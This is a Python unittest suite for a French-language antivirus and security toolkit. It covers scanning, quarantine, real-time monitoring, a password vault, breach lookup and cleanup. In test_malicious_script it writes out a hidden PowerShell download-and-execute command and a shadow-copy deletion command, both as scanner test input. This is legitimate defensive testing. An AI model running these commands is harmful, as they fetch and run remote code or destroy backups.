import os
import tempfile
import threading
import time
import unittest
from pathlib import Path

os.environ["UNTECH_HOME"] = tempfile.mkdtemp(prefix="untech-home-")

from untech import cleaner, leaks, passwords, system
from untech.quarantine import Quarantine
from untech.realtime import RealtimeMonitor
from untech.scanner import SUSPECT, THREAT, Scanner
from untech.signatures import SignatureDB, eicar_bytes, parse_hash_list
from untech.vault import Vault, VaultError, WrongPassword


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.db = SignatureDB(self.tmp / "sig.json")
        self.scanner = Scanner(self.db, exclude=[self.tmp / "q"])


class ScannerTests(Base):
    def test_eicar_detected(self):
        f = self.tmp / "test.com"
        f.write_bytes(eicar_bytes())
        det = self.scanner.scan_file(f)
        self.assertEqual(det.severity, THREAT)
        self.assertIn("EICAR", det.threat)

    def test_eicar_embedded_detected_by_pattern(self):
        f = self.tmp / "big.bin"
        f.write_bytes(b"\0" * 5000 + eicar_bytes() + b"\0" * 5000)
        self.assertEqual(self.scanner.scan_file(f).source, "Signature")

    def test_clean_file(self):
        f = self.tmp / "notes.txt"
        f.write_text("bonjour")
        self.assertIsNone(self.scanner.scan_file(f))

    def test_custom_hash(self):
        f = self.tmp / "x.exe"
        f.write_bytes(b"MZ fake malware")
        import hashlib
        self.db.add_hashes({hashlib.sha256(b"MZ fake malware").hexdigest(): "Trojan.Test"})
        self.assertEqual(self.scanner.scan_file(f).threat, "Trojan.Test")
        self.assertEqual(len(SignatureDB(self.tmp / "sig.json")), 2)   # persisté

    def test_double_extension(self):
        f = self.tmp / "Facture.pdf.exe"
        f.write_bytes(b"MZ")
        self.assertEqual(self.scanner.scan_file(f).severity, SUSPECT)
        g = self.tmp / "setup.v2.exe"
        g.write_bytes(b"MZ")
        self.assertIsNone(self.scanner.scan_file(g))

    def test_malicious_script(self):
        f = self.tmp / "run.ps1"
        f.write_text("powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://x')\"")
        self.assertEqual(self.scanner.scan_file(f).severity, SUSPECT)
        r = self.tmp / "ransom.bat"
        r.write_text("vssadmin delete shadows /all /quiet")
        self.assertIsNotNone(self.scanner.scan_file(r))
        ok = self.tmp / "backup.bat"
        ok.write_text("robocopy C:\\Docs D:\\Backup /MIR")
        self.assertIsNone(self.scanner.scan_file(ok))

    def test_scan_tree_and_exclusion_and_cancel(self):
        (self.tmp / "a" / "b").mkdir(parents=True)
        (self.tmp / "a" / "b" / "v.com").write_bytes(eicar_bytes())
        (self.tmp / "a" / "ok.txt").write_text("ok")
        (self.tmp / "q").mkdir()
        (self.tmp / "q" / "hidden.com").write_bytes(eicar_bytes())
        rep = self.scanner.scan([str(self.tmp / "a"), str(self.tmp / "q")])
        self.assertEqual(rep.files_scanned, 2)
        self.assertEqual(len(rep.detections), 1)
        ev = threading.Event(); ev.set()
        self.assertTrue(self.scanner.scan([str(self.tmp)], cancel=ev).cancelled)

    def test_defender_is_consulted(self):
        class FakeDefender:
            def scan_file(self, p):
                return "Trojan:Win32/Fake" if p.name == "bad.exe" else None
        s = Scanner(self.db, defender=FakeDefender())
        (self.tmp / "bad.exe").write_bytes(b"MZ1")
        (self.tmp / "good.exe").write_bytes(b"MZ2")
        self.assertEqual(s.scan_file(self.tmp / "bad.exe").source, "Microsoft Defender")
        self.assertIsNone(s.scan_file(self.tmp / "good.exe"))
        self.assertIsNone(s.scan_file(self.tmp / "bad.exe", use_defender=False))

    def test_parse_hash_list(self):
        h = "a" * 64
        out = parse_hash_list(f"# commentaire\n{h}\n{'B'*64}, Emotet\n", "X")
        self.assertEqual(out, {h: "X", "b" * 64: "Emotet"})

    def test_defender_output_parse(self):
        from untech.defender import parse_threat
        out = "Scan starting...\nThreat                  : Virus:DOS/EICAR_Test_File\nResources : 1 total"
        self.assertEqual(parse_threat(out), "Virus:DOS/EICAR_Test_File")


class QuarantineTests(Base):
    def test_roundtrip(self):
        q = Quarantine(self.tmp / "q")
        f = self.tmp / "evil.com"
        f.write_bytes(eicar_bytes())
        entry = q.add(f, "EICAR", "Signature")
        self.assertFalse(f.exists())
        blob = (self.tmp / "q" / f"{entry['id']}.bin").read_bytes()
        self.assertNotIn(b"EICAR", blob)                     # neutralisé
        self.assertIsNone(self.scanner.scan_file(self.tmp / "q" / f"{entry['id']}.bin"))
        self.assertEqual(len(q), 1)
        dest = q.restore(entry["id"])
        self.assertEqual(dest.read_bytes(), eicar_bytes())
        self.assertEqual(len(q), 0)

    def test_restore_does_not_overwrite_and_delete(self):
        q = Quarantine(self.tmp / "q")
        f = self.tmp / "a.txt"
        f.write_text("v1")
        e = q.add(f)
        f.write_text("new")
        dest = q.restore(e["id"])
        self.assertEqual(dest.name, "a (restauré).txt")
        self.assertEqual(f.read_text(), "new")
        e2 = q.add(dest)
        q.delete(e2["id"])
        self.assertEqual(q.items(), [])


class RealtimeTests(Base):
    def test_detects_new_file_after_stable(self):
        watch = self.tmp / "dl"
        (watch / "sub").mkdir(parents=True)
        (watch / "old.com").write_bytes(eicar_bytes())        # préexistant : ignoré
        found = []
        m = RealtimeMonitor([str(watch)], self.scanner, found.append)
        m.prime()
        (watch / "sub" / "new.com").write_bytes(eicar_bytes())
        (watch / "dl.crdownload").write_bytes(eicar_bytes())   # téléchargement partiel
        m.poll_once()
        self.assertEqual(found, [])                            # attend la stabilité
        m.poll_once()
        self.assertEqual([Path(d.path).name for d in found], ["new.com"])
        m.poll_once()
        self.assertEqual(len(found), 1)                        # pas de doublon

    def test_checked_only_reported_for_clean_files(self):
        watch = self.tmp / "dl2"
        watch.mkdir()
        checked, found = [], []
        m = RealtimeMonitor([str(watch)], self.scanner, found.append, on_checked=checked.append)
        m.prime()
        (watch / "virus.com").write_bytes(eicar_bytes())
        (watch / "propre.txt").write_text("ok")
        m.poll_once()
        m.poll_once()
        self.assertEqual([Path(d.path).name for d in found], ["virus.com"])
        self.assertEqual([Path(p).name for p in checked], ["propre.txt"])

    def test_thread_start_stop(self):
        m = RealtimeMonitor([str(self.tmp)], self.scanner, lambda d: None, interval=0.05)
        m.start(); time.sleep(0.2); m.stop(); m.join(2)
        self.assertFalse(m.is_alive())


class VaultTests(Base):
    def test_create_unlock_crud(self):
        v = Vault(self.tmp / "vault.json")
        with self.assertRaises(VaultError):
            v.create("court")
        v.create("MotDePassePrincipal!")
        eid = v.add("exemple.fr", "moi@exemple.fr", "s3cr3t-Très", "note")
        raw = (self.tmp / "vault.json").read_text()
        self.assertNotIn("s3cr3t", raw)
        self.assertNotIn("exemple.fr", raw)
        v.lock()
        with self.assertRaises(VaultError):
            v.entries
        v2 = Vault(self.tmp / "vault.json")
        with self.assertRaises(WrongPassword):
            v2.unlock("mauvais mot de passe")
        v2.unlock("MotDePassePrincipal!")
        self.assertEqual(v2.get(eid)["password"], "s3cr3t-Très")
        v2.update(eid, password="nouveau")
        v2.change_master("MotDePassePrincipal!", "AutreMotDePasse2")
        v3 = Vault(self.tmp / "vault.json")
        v3.unlock("AutreMotDePasse2")
        self.assertEqual(v3.get(eid)["password"], "nouveau")
        v3.delete(eid)
        self.assertEqual(v3.entries, [])


class PasswordTests(unittest.TestCase):
    def test_generate(self):
        for _ in range(50):
            p = passwords.generate(16)
            self.assertEqual(len(p), 16)
            self.assertTrue(any(c.isupper() for c in p) and any(c.islower() for c in p))
            self.assertTrue(any(c.isdigit() for c in p) and any(c in passwords.SYMBOLS for c in p))
        p = passwords.generate(30, symbols=False, avoid_ambiguous=True)
        self.assertFalse(set(p) & passwords.AMBIGUOUS)
        with self.assertRaises(ValueError):
            passwords.generate(lower=False, upper=False, digits=False, symbols=False)

    def test_strength(self):
        self.assertEqual(passwords.strength("azerty")[0], 0)
        self.assertEqual(passwords.strength("Azerty123!")[0], 0)
        self.assertLessEqual(passwords.strength("aaaaaaaaaaaa")[0], 1)
        self.assertEqual(passwords.strength(passwords.generate(20))[0], 4)


class LeakTests(unittest.TestCase):
    def test_k_anonymity(self):
        import hashlib, io
        sha = hashlib.sha1(b"password").hexdigest().upper()
        seen = {}

        class Resp(io.BytesIO):
            def __enter__(self): return self
            def __exit__(self, *a): pass

        def opener(req, timeout):
            seen["url"] = req.full_url
            return Resp(f"0000000000000000000000000000000000A:0\r\n{sha[5:]}:9545824\r\n".encode())

        self.assertEqual(leaks.pwned_count("password", opener=opener), 9545824)
        self.assertTrue(seen["url"].endswith("/" + sha[:5]))
        self.assertNotIn("password", seen["url"].split("/range/")[1].lower())
        self.assertEqual(leaks.parse_range("ABC:3", "abd"), 0)


class CleanerTests(unittest.TestCase):
    def test_analyze_and_clean_old_files_only(self):
        root = Path(tempfile.mkdtemp())
        (root / "d").mkdir()
        old, new = root / "d" / "old.tmp", root / "new.tmp"
        old.write_bytes(b"x" * 1000); new.write_bytes(b"y" * 10)
        t = time.time() - 7200
        os.utime(old, (t, t))
        cat = cleaner.CleanCategory("t", "Test", [root])
        cleaner.analyze([cat])
        self.assertEqual((cat.size, cat.count), (1000, 1))
        freed, deleted, failed = cleaner.clean([cat])
        self.assertEqual((freed, deleted, failed), (1000, 1, 0))
        self.assertTrue(new.exists() and not (root / "d").exists() and root.exists())

    def test_human_size(self):
        self.assertEqual(cleaner.human_size(512), "512 o")
        self.assertEqual(cleaner.human_size(1536), "1,5 Ko")
        self.assertEqual(cleaner.human_size(3 * 1024 ** 3), "3,0 Go")


class SystemTests(unittest.TestCase):
    def test_remote_findings(self):
        out = system.remote_access_findings(["explorer.exe", "AnyDesk.exe", "anydesk.exe"], rdp=True)
        self.assertEqual(out[0][0], "AnyDesk")
        self.assertEqual(out[-1][0], "Bureau à distance Windows (RDP)")
        self.assertEqual(system.remote_access_findings(["chrome.exe"], rdp=False), [])


if __name__ == "__main__":
    unittest.main()
